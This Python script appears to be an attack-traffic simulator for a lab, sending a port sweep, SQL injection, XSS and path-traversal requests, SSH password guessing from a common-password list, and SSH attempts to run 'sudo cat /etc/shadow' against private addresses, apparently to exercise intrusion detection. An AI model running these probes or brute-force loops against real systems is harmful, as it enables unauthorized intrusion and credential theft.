from __future__ import annotations

import subprocess
import sys
import time


WEB_TARGET = "http://192.168.1.10"
SSH_TARGET = "192.168.1.10"
DB_TARGET = "192.168.1.11"


def run(cmd: list[str], delay: float = 0.0) -> None:
    subprocess.run(cmd, check=False)
    if delay:
        time.sleep(delay)


def phase_1() -> None:
    for host in (SSH_TARGET, DB_TARGET):
        for port in range(20, 30):
            run(["curl", "-m", "2", f"http://{host}:{port}"], delay=0.1)


def phase_2() -> None:
    payloads = [
        "/login.php?id=1 OR 1=1",
        "/search?q=<script>alert(1)</script>",
        "/../../../../etc/passwd",
        "/report?name=' UNION SELECT password FROM users --",
    ]
    user_agents = ["sqlmap", "nikto"]
    for payload in payloads:
        run(["curl", "-A", user_agents[0], f"{WEB_TARGET}{payload}"], delay=0.2)
    for agent in user_agents:
        run(["curl", "-A", agent, f"{WEB_TARGET}/"], delay=0.2)


def phase_3() -> None:
    passwords = ["admin", "root", "password", "123456", "qwerty", "toor", "changeme", "welcome", "ubuntu", "test123"]
    for password in passwords:
        run(["sshpass", "-p", password, "ssh", "-o", "StrictHostKeyChecking=no", f"demo@{SSH_TARGET}", "true"], delay=0.5)


def phase_4() -> None:
    commands = [
        "sudo cat /etc/shadow",
        "su - root",
        "sudo -s",
    ]
    for command in commands:
        run(["sshpass", "-p", "wrongpass", "ssh", "-o", "StrictHostKeyChecking=no", f"demo@{SSH_TARGET}", command], delay=1)


def main() -> None:
    phase = sys.argv[1] if len(sys.argv) > 1 else "all"
    mapping = {"1": phase_1, "2": phase_2, "3": phase_3, "4": phase_4}
    if phase == "all":
        for name in ("1", "2", "3", "4"):
            mapping[name]()
        return
    if phase not in mapping:
        raise SystemExit("usage: python attack_simulator.py [1|2|3|4|all]")
    mapping[phase]()


if __name__ == "__main__":
    main()
